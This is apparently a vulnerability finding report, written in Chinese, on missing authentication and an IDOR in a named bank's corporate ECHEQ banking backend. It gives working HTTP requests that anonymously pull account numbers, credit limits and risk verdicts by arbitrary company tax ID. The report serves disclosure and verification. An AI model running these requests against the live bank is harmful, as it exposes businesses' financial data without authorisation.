# OBE ECHEQ 模块 BFF 完全缺失鉴权：匿名可写 + 数据面按任意 CUIT 取账号/额度/风控结论

目标形态：`https://empresas.supervielle.com.ar/obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/`

> 合并说明：本条最初由 finding#822（匿名可调写/动作端点 + 异常栈）建立，后由 finding#823（数据面未授权 IDOR：账号/授信额度/风控结论）补全。同一 BFF、同一根因（不校验 Authorization/会话/归属），故合并为一条。

## 1. 背景与范围

- OBE 是企业网银 SPA（路径 `/obe/`），每个业务模块有自己的 BFF，前缀 `/obe/modulos/<modulo>/api/v1.0/`。
- 本模块对应「企业 ECHEQ（电子支票）贴现 / bandeja-cheques-echeq」。
- 该模块 BFF **完全不校验 `Authorization`**：无头与携带过期演示 JWT 的响应逐字节相同。
- 匿名可触及 30+ 端点，包括 `financiacion/operation/evaluation`（融资申请提交，DTO 已还原）、`controlRiesgo`、`controlRiesgoSinRecurso`、`disponible`、`cliente`、`documentos`、`Descargar`、`Consultar`、`cda/*`、`permisos`、`challenge`、`Aceptar`、`Verificar`、`user-session`。
- 两类影响：
  - **动作面**：匿名可驱动接受条款 / MFA challenge / CDA 生成等写或动作端点；
  - **数据面（更严重）**：`cliente` / `disponible` / `controlRiesgoSinRecurso` 完全不校验归属，CUIT 全部来自请求体，返回真实银行账号、真实授信额度与信用风控结论。

## 2. 前置条件

1. 无需任何认证 / Cookie / Token / 会话。
2. 一个企业 CUIT。演示值可从公开 SPA bundle 中取：完整下载
   `/obe/modulos/bandeja-cheques-echeq/995.4afe446c3a80ae4e.js`（约 6.4MB）与
   `assets/settings.json`，其中内嵌演示 JWT 的 `cuitEmpresaSeleccionada` 字段即为演示企业 CUIT。
3. 网络直连（`curl --noproxy '*'` 或 `requests.Session().trust_env=False`）。
4. 限速 ≥3s/请求；只做只读验证，勿对真实客户做写操作。

> 以下示例中的 CUIT / CUIL 均为公开 bundle 内的**演示值**或机构公开号码，不对应真实客户。

## 3. 复现步骤 A：证明鉴权层根本不读令牌

### 3.1 匿名读默认会话 → 默认用户 CUIL

```http
GET /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/user-session HTTP/1.1
Host: empresas.supervielle.com.ar
Accept: application/json
(无 Authorization / Cookie)

HTTP/1.1 200
"23959514739"
```

说明存在固定的服务端默认会话上下文，且不要求认证。

### 3.2 匿名接受企业条款（写语义）

```http
GET /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/Aceptar?Cuit=33517471459 HTTP/1.1
Host: empresas.supervielle.com.ar
Accept: application/json
(无 Authorization)

HTTP/1.1 200
true
```

### 3.3 匿名驱动 MFA challenge

```http
POST /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/challenge HTTP/1.1
Host: empresas.supervielle.com.ar
Content-Type: application/json

{"cuitEmpresa":"33517471459"}

HTTP/1.1 200
{"message":"El usuario no esta enrolado en Soft token, solicite el enrolamiento de soft token.",
 "mfa":"SOFT_TOKEN","status":"NO_ENROLADO_SOFT_TOKEN",
 "respuesta":null,"medioEnvio":null,"destinatario":null,"identificador":null}
```

### 3.4 匿名进入 CDA 生成处理器 → 内部异常栈

```http
GET /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/cda/generar/33517471459 HTTP/1.1
Host: empresas.supervielle.com.ar
Accept: application/json

HTTP/1.1 400
message 内嵌 "ServiceUnavailableException: GenerateCda"
stackTrace 含:
  /src/Infrastructure/BFF.Obe.Bandeja.ChequeEcheq.Infrastructure.DataBase/Repositories/Documentos/Cda/CdaRepository.cs:line 69
source: BFF.Obe.Bandeja.ChequeEcheq.Infraestructure
```

### 3.5 证否「其实在验令牌」的两组对照

对同一端点分别发：

- 无 `Authorization`
- 带过期演示 JWT（bundle 内 test0506：`cuil=23959514739`，`cuitEmpresaSeleccionada=33517471459`，`exp=2024-02-20`）

```http
POST /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/permisos HTTP/1.1
Host: empresas.supervielle.com.ar
Content-Type: application/json

{}
```

两种情况下响应**逐字节相同**：

```text
HTTP/1.1 500
"ForbiddenException: El usuario no tiene permiso sobre la empresa seleccionada"
```

`GET .../v1.0/Verificar?Cuit=33517471459` 同样逐字节相同（`No se encontro el usuario`）。

结论：鉴权层根本不读 `Authorization`；企业权限来自服务端默认上下文。

## 4. 复现步骤 B：数据面未授权 IDOR（finding#823 核心）

### 4.1 按任意企业 CUIT 批量取银行账号

```http
POST /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/cliente HTTP/1.1
Host: empresas.supervielle.com.ar
Content-Type: application/json
Accept: application/json
(无 Authorization / Cookie)

{"Cuit":["33517471459","30711761337","30500001735"]}

HTTP/1.1 200
[{"cuit":"33517471459","cuentas":[{"firma":"T","numeroCuenta":18635,"titularidad":1}]},
 {"cuit":"30711761337","cuentas":[{"firma":"T","numeroCuenta":3194344,"titularidad":1}]},
 {"cuit":"30500001735","cuentas":[{"firma":"T","numeroCuenta":3130560,"titularidad":1}]}]
```

`Cuit` 支持数组批量；服务端不校验调用者与该 CUIT 的关系，账号由数据库按 CUIT 直查返回。第三个为银行本行 CUIT 也照常返回。

### 4.2 按 CUIT + 账号取真实授信额度

```http
POST /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/disponible HTTP/1.1
Host: empresas.supervielle.com.ar
Content-Type: application/json

{"Cuit":"30711761337","NumeroCuenta":3194344,"TipoOperacion":5,"Moneda":80,"Pais":80,"TipoDocumento":1}

HTTP/1.1 200
{"importeDisponible":600000.0,
 "resultadoSaldoDisponible":{
   "semaforo":{"codigo":3,"descripcion":"Naranja"},
   "regla":[{"nombre":"Disponibilidad de linea sin operación.","codigo":1,
             "descripcion":"Línea disponible.","id":8},
            {"nombre":"Vigencia de línea.","codigo":3,
             "descripcion":"Línea vencida.","id":1}]},
 "paquete":996.0}
```

返回的是该企业真实可用授信（样例 600,000 ARS）与额度校验规则明细。

### 4.3 让风控引擎对任意 cedente/firmante CUIT 出具结论

```http
POST /obe/modulos/financiacion/bandeja-cheques-echeq/api/v1.0/controlRiesgoSinRecurso HTTP/1.1
Host: empresas.supervielle.com.ar
Content-Type: application/json

{"idEvaluacion":"0","tipoOperacion":1,"moneda":80,
 "cedente":{"numeroDocumento":"33517471459","tipoDocumento":1,"pais":80,"cuentaBantotal":10186351},
 "firmantes":[{"numeroDocumento":"30711761337","tipoDocumento":1,"pais":80,
   "cuentaCliente":3194344,
   "cheques":[{"fechaVencimiento":"2027-12-01","monto":1500.0,"idCheque":900001}]}]}

HTTP/1.1 200
{"firmantes":[{"reglas":[{"nombre":"Cendeu","codigo":1},{"nombre":"Rechazos","codigo":1}],
   "cheques":[{"id":900001,"plazo":23,"semaforo":"3"}],
   "linea":{"monto":0.0,"utilizadoDespues":1500.0,"excesoMonto":1500.0}}],
 "plazoPromedioPonderado":23.0,
 "semaforoGeneralOperacion":3,
 "atribucion":{"requiereAutorizacion":true,
               "rol":[{"nivel":0,"equipo":["BPM_LD_DCPD"]},
                      {"nivel":2,"equipo":["BPM_AC2_DCPD"]}]},
 "guid":"<uuid>"}
```

要点：
- `SinRecurso` 意味着不需要先有真实业务资源，请求体自带 cedente/firmante/cheque 即可触发风控；
- 回吐 Cendeu（BCRA 中央负债）/支票拒付规则结果、semaforo、以及**内部审批组/工作流层级**（BPM_LD_DCPD / BPM_AC2_DCPD），每次签发 `guid`；
- 可作为对第三方企业信用状况的 oracle，也是内部工作流结构泄露。

## 5. 其他匿名可达业务面（只读证据）

| 请求 | 回显 |
|---|---|
| `GET .../v1.0/documentos` | 200 业务 JSON |
| `GET .../v1.0/Descargar?Cuit=<CUIT>` | 200，79,854 B PDF |
| `GET .../v1.0/Consultar` | 200，38,303 B 条款文本 |
| `POST .../v1.0/cda/validar {"token":"000000"}` | 200 `{"identificador":"mbt_14127599","usuario":"14127599"}` |

## 6. 判据

满足其中 2 条以上即判定成立：

1. `user-session` 无凭据返回 200 且 body 为数字串；
2. `Aceptar` 无凭据返回 200 `true`；
3. `challenge` 无凭据返回 200 且含 `mfa` / `status` 业务字段；
4. 任一错误页回吐 `.NET` `stackTrace` / 内部源码路径 / BFF 命名空间；
5. 无头与带过期 JWT 的同一请求响应逐字节一致；
6. `cliente` 无凭据 200 且 body 含 `numeroCuenta` / `titularidad`；
7. `disponible` 返回 `importeDisponible` 数值与额度规则；
8. `controlRiesgoSinRecurso` 对 body 内 CUIT 返回 `reglas` / `semaforo` / `guid`；
9. 不同 CUIT 返回不同账号/额度（排除固定演示数据回放）；
10. 对照：同 host 的 `permisos` / `usuarios` 在无企业权限时返回 ForbiddenException（证明不是网关整体放行）。

## 7. 常见失败原因

- **本机代理**：未加 `--noproxy '*'` / `trust_env=False`，拿到代理页造成假 200 或假 401 —— 本类目标最常见的误判。
- **把 500 ForbiddenException 当成有鉴权**：这是业务层抛出的企业权限异常，说明请求已经穿过鉴权层进入了业务代码。
- **cda/generar 返回 400**：下游 CDA 后端 `ServiceUnavailable`，不是鉴权拦截；400 里的异常栈反而是泄露证据。
- **请求过密**：可能触发风控，保持 ≥3s 间隔。
- **用真实客户 CUIT 批量枚举**：未授权的数据获取，禁止；仅用公开 bundle 演示值 + 机构公开 CUIT 做定性验证。

## 8. 影响与边界

- 影响：未授权调用企业 ECHEQ 贴现模块的写/动作端点；**匿名按任意企业 CUIT 获取行内账号、真实授信额度、信用风控结论**；内部异常栈、源码结构、默认用户 CUIL、内部审批组泄露。
- 证据边界：验证时服务端默认用户对企业权限校验返回 `ForbiddenException`，CDA 后端 `ServiceUnavailable`，因此**未在演示企业名下完成完整融资操作**；未对真实客户/真实企业做任何写操作。
- 复测降级条件：若同一无头请求 `Aceptar` 不再返回 200 `true`、`challenge` 不再返回业务状态 JSON、`cliente`/`disponible`/`controlRiesgoSinRecurso` 返回 401/403 或开始校验 CUIT 归属，则本条降级。